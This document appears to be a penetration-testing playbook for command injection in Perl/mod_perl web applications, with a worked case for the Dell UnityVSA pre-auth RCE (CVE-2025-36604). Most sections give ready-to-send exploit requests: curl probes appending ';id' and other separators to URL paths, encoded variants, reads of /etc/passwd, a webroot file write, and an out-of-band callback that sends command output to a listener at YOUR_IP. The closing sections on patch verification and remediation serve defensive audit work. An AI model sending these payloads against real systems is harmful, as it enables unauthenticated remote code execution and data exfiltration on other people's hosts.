## Perl Command-Execution Sinks

## When to use

Apply this playbook when auditing Perl-based CGI/FastCGI/mod_perl applications for command injection, when triaging a reported pre-auth RCE in a Perl web stack, or when validating a suspected backtick/system sink in request-handling code.

Prerequisite for every technique below: authenticated or pre-auth reachability of the sink from attacker-controlled input, **plus** an actual shell invocation in the data path. mod_perl presence and URL access alone are not injection.

---

## 1. Inventory Perl Shell-Execution Sinks

### When to use
First pass over a Perl codebase (or a diff of one) to identify every point where request data can reach a shell.

### Actions

1. Grep the tree for the five dangerous primitives:

```bash
rg -n --type-add 'pl:*.{pl,pm,cgi,pl.cgi,inc}' -tpl \
  '`|qx[\{\(\[/]|system\s*\(|open\s*[^,]*\|[^|]*|IPC::Open3|exec\s*\('```

2. Classify each hit by shell involvement:

| Sink | Shell used? | Safe variant | Notes |
|---|---|---|---|
| `` my $out = `cmd` `` | Yes, always | `open3` / list `system` | Backticks and `qx//` always go through the shell |
| `system("cmd $x")` (1 arg) | Yes, if the string contains metacharacters | `system(PROG, LIST)` | Single scalar is shell-parsed |
| `system('prog', $arg)` (list) | No | — | Argument vector, no shell |
| `open my $fh, "cmd \|"` / `"\| cmd"` | Yes | `open $fh, '-|', PROG, LIST` | 2-arg open with pipe is shell-parsed |
| `open my $fh, 'cmd', $arg` | No | — | 3-arg open, no shell |
| `IPC::Open3` with one command scalar | Yes (inherits single-string shell handling) | `open3($w,$r,$e, PROG, LIST)` | Pass program and args as separate list elements |
| `system('/bin/sh','-c',$str)` | Yes, explicitly | remove entirely | Dangerous despite list form |

3. For every hit, trace back to an entry point. In mod_perl, the classic request-derived sources are:
   - `$r->uri()` — request path, raw
   - `$r->args()` — query string
   - `$r->headers_in->get('Header-Name')`
   - `$r->content()` / `read($r, $buf, ...)` — request body

```bash
rg -n '\$r->(uri|args|content|headers_in)' -tpl
```

4. Build the call chain: **sink → helper → handler entry**. A sink two helper frames away from `$r` is still exploitable; document the intermediate functions explicitly in the report.

5. Flag "fixed everywhere but one branch" regressions: search for `if`/`elsif`/`unless` blocks around the sink and compare quoting/sanitization in each branch.

```bash
rg -n -B4 -A4 '`|system\s*\(\s*\$|qx\{' -tpl
```

---

## 2. Establish mod_perl Handler Reachability

### When to use
Before sending payloads, confirm the request actually enters the Perl module. Miss the handler scope and every payload is a silent404/no-op.

### Preconditions
- Access to the application host or its `httpd.conf` (or a config dump). Unauthenticated if the config is exposed via a known path; otherwise require host access.

### Actions

1. Locate Perl module registration and handler scopes:

```bash
rg -n 'PerlModule|PerlRequire|mod_perl|<Location|PerlPassEnv|PerlSetVar' /etc/httpd/conf /etc/apache2 2>/dev/null
```

2. Extract the concrete scope examples:

| Directive | Meaning |
|---|---|
| `PerlModule MOD_SEC_EMC::AccessHandler` | registers the Perl module as a handler |
| `<Location /path>` | scope in which the handler runs |
| `PerlAccessHandler` / `<Location ...> SetHandler` | dispatch type |

3. Enumerate candidate resolvable paths covered by the handler scope. Any path inside the `<Location>` block works; paths outside never reach the sink.

4. Confirm the module's dispatch conditions. Typical pre-auth triggers:
   - missing/invalid auth cookie → redirect/login branch
   - query parameter or header selecting a mode (`type=login`)
   - specific `Accept`/`User-Agent` handling - path prefix or extension match

5. Baseline the target with a plain, harmless request and note the status code, body, and any redirect:

```bash
curl -sk -o /dev/null -D - https://target/ui/health
```

6. Compare the baseline against an unauthenticated request (no cookies) to detect the pre-auth branch difference. The login branch usually responds differently (302/401/HTML login page).

---

## 3. Send the Pre-Auth Injection Probe

### When to use
Once the handler path and the unauthenticated branch are confirmed.

### Preconditions
- A resolvable path inside the handler scope.
- The unauthenticated branch taken (no session cookie, expected header absent).

### Actions

1. Send the raw request. Metacharacters in the request-URI path are carried verbatim into `$r->uri()`:

```http
GET /ui/health;id HTTP/1.1
Host: target
Connection: close
```

```bash
curl -sk --path-as-is 'https://target/ui/health;id' -D -
```

2. Use `--path-as-is` in curl so the `;` is not normalized or re-encoded. Repeat with each separator.

3. Watch the response for command output:
   - `uid=` / `gid=` → command executed
   - HTTP 500 with Perl error text → sink reached, syntax broken (still proves reachability)
   - Identical response to baseline → sink not reached; re-check handler scope and branch condition

4. If output is not in the response body, check for blind exfiltration: make the command sleep or write to an out-of-band location.

```http
GET /ui/health;sleep+10 HTTP/1.1
Host: target
Connection: close
```

```bash
curl -sk --path-as-is -w 'time=%{time_total}\n' 'https://target/ui/health;sleep+10'
```

5. Confirm execution by reading the delay difference against the baseline timing.

---

## 4. Payload Selection by Quoting Context

### When to use
Choosing the separator that actually terminates the intended command in the surrounding string.

### Actions

1. Read the vulnerable branch and determine the quote context of the tainted variable:

| Context | Payload family | Example suffix |
|---|---|---|
| Unquoted in a command string | Any metachar | `;id` |
| Inside single quotes | Escape the quote | `';id;'` |
| Inside double quotes | `$()`, backticks, `;` | `$(id)`, `` `id` `` |
| Command already has fixed args after the URI | Terminate + comment rest | `;id#`, `&&/usr/bin/id#` |

2. Enumerate separator candidates one at a time, in this order:

```bash
for p in ';' '&&' '|' '`' '$()' '%0A'; do
  curl -sk --path-as-is "https://target/ui/health${p}id" -D - | head -20
done
```

3. Use `#` to neutralize a trailing fixed argument or closing quote when the remainder of the command would otherwise fail:

```http
GET /ui/health;id# HTTP/1.1
Host: target
Connection: close
```

4. If the sink is `system(PROG, LIST)` (no shell), metacharacters are inert — stop and look for an explicit `sh -c` or a second, shadowed sink.

5. If the target normalizes `;` in paths, try encoded variants:

```bash
curl -sk --path-as-is 'https://target/ui/health%3Bid' -D -
curl -sk --path-as-is 'https://target/ui/health%0Aid' -D -
```

6. For blind confirmation with a unique marker, generate and embed it:

```bash
MARK="pwn_$(date +%s)_$RANDOM"
curl -sk --path-as-is "https://target/ui/health;echo+${MARK}" -D -
```

---

## 5. Exploit Variants for Common Sink Shapes

### When to use
Same reachability, different Perl primitive — adjust the payload to the exact sink form.

| Sink | Payload shape | Note |
|---|---|---|
| `` `my $cmd` `` | `;id` in URI | Shell always; simplest case |
| `system($cmd)` one-arg | `;id` in URI | Shell only if metacharacters present in the string |
| `open $fh, "$cmd \|"` | `;id` in URI | 2-arg open with pipe → shell |
| `open $fh, "\| $cmd"` | `;id` in URI | Same, reversed |
| `IPC::Open3($w,$r,$e,$cmd)` | `;id` in URI | Single scalar inherits shell handling |
| `system('/bin/sh','-c',$cmd)` | `;id` in URI | Shell explicit |

### Actions

1. Match the row to the sink you confirmed in section 1.
2. Use one payload family at a time; do not stack multiple separators in the first probe.
3. Prefer commands with no arguments that need quoting:

```bash
id
whoami
uname -a
cat /etc/passwd
```

4. If quoting forces argument problems, use commands that tolerate trailing garbage, or terminate with `#`.

---

## 6. Blind / Out-of-Band Confirmation

### When to use
The response body is static or sanitized, but you need proof of execution.

### Preconditions
- Outbound egress from the target host to a listener you control.

### Actions

1. Start a listener:

```bash
nc -lvnp 4444
```

2. Trigger a callback from the target:

```http
GET /ui/health;curl+http://YOUR_IP:4444/$(id|base64|tr+/+-) HTTP/1.1
Host: target
Connection: close
```

```bash
curl -sk --path-as-is "https://target/ui/health;curl+http://YOUR_IP:4444/\$(id|base64|tr+/+-)" -D -
```

3. Fallback without a listener: timing oracle.

```bash
curl -sk --path-as-is -w 'time=%{time_total}\n' 'https://target/ui/health;sleep+15'
```

4. Fallback file-write: write a file into a web-served directory and fetch it over HTTP.

```http
GET /ui/health;echo+PWNED>/var/www/html/pwn.txt HTTP/1.1
Host: target
Connection: close
```

5. Record the marker and the exact request as the proof-of-concept artifact.

---

## 7. Case Pattern: Dell UnityVSA Pre-Auth RCE (CVE-2025-36604)

### When to use
Triaging a Dell Unity / UnityVSA / Unity XT appliance reported vulnerable, or hunting the same code pattern in sibling products.

### Preconditions
- CVE-2025-36604 unpatched. Fixed by Dell PSIRT DSA-2025-281 (applies to Dell Unity, UnityVSA, Unity XT) — check the installed build before spending time on exploitation.
- The appliance exposes the UnityVSA web interface.

### Actions

1. Identify the vulnerable component and confirm the version/build is pre-patch.

2. Locate the sink in the Perl module — pattern: `AccessTool.pm`, function `getCASURL`, where a command string is built and executed with backticks, with the request URI appended in the `login` branch:

```perl
sub getCASURL {
    ...
    my $exec_cmd = "...";
    if ($type eq 'login') {
        $exec_cmd .= $uri;   # $uri derived from $r->uri() -> attacker controlled
        my $out = `$exec_cmd`; # backticks -> shell
    }
}
```

3. Confirm the handler registration and scope in `httpd.conf` — `PerlModule MOD_SEC_EMC::AccessHandler` plus the applicable access-handler configuration.

4. Map the call chain:

```text
MOD_SEC_EMC::AccessHandler
  -> make_return_address($r)
    -> getCASLoginURL(..., type="login")
      -> getCASURL(..., $uri, "login")
```

5. Trigger the unauthenticated branch by omitting the expected authentication cookie, so `type == "login"` is selected.

6. Use a path inside the handler's scope. A path outside the scope means the module never runs and the sink is never hit — this is the usual reason a payload "does nothing".

7. Send the probe:

```http
GET /ui/health;id HTTP/1.1
Host: target
Connection: close
```

8. Confirm by response body or by out-of-band callback (section 6).

---

## 8. Negative Testing / Hardening Verification

### When to use
Validating a fix, or reviewing a patch for the "one branch left unescaped" regression.

### Actions

1. Confirm the patched build is installed (vendor advisory + on-box version string).

2. Re-run every payload family from section 4 against the patched target with the same path and session state that worked pre-patch.

3. Expected results for a correct fix:
   - no command output in the response body
   - no timing anomaly from `sleep`
   - no outbound callback to the listener
   - no marker file written

4. Check the diff for branch coverage rather than a single global sanitizer:

```bash
git diff <bad-commit> <fix-commit> -- '*.pm' '*.pl' | rg -n -C6 'system|open|qx|`'
```

5. A fix that sanitizes only the authenticated branch while the `login`/redirect branch still concatenates the raw URI is not a fix.

6. Confirm the fix did not simply swap the shell for another shell call (`system('/bin/sh','-c', ...)`).

---

## 9. Remediation Guidance to Report

### Actions

1. Recommend argument-vector execution with no shell, listing the program and each argument separately:

```perl
system('/usr/bin/curl', '--silent', '--', $safe_url);
```

2. Recommend 3-argument `open` and `open3` with separate list elements where output capture is required:

```perl
open my $fh, '-|', '/usr/bin/curl', '--silent', '--', $safe_url
    or die "open failed: $!";
```

3. Where a shell is unavoidable: apply consistent escaping on every branch, treat `$r->uri()` as hostile, and use `URI::Escape` for path/query components plus a strict allowlist.

4. Recommend removing command execution from authentication/redirect code paths entirely.

5. Recommend a uniform sanitizer call placed immediately before every sink, not per-branch, so new branches inherit it.

6. For the Dell case, cite the vendor advisory (DSA-2025-281) as the supported remediation path.
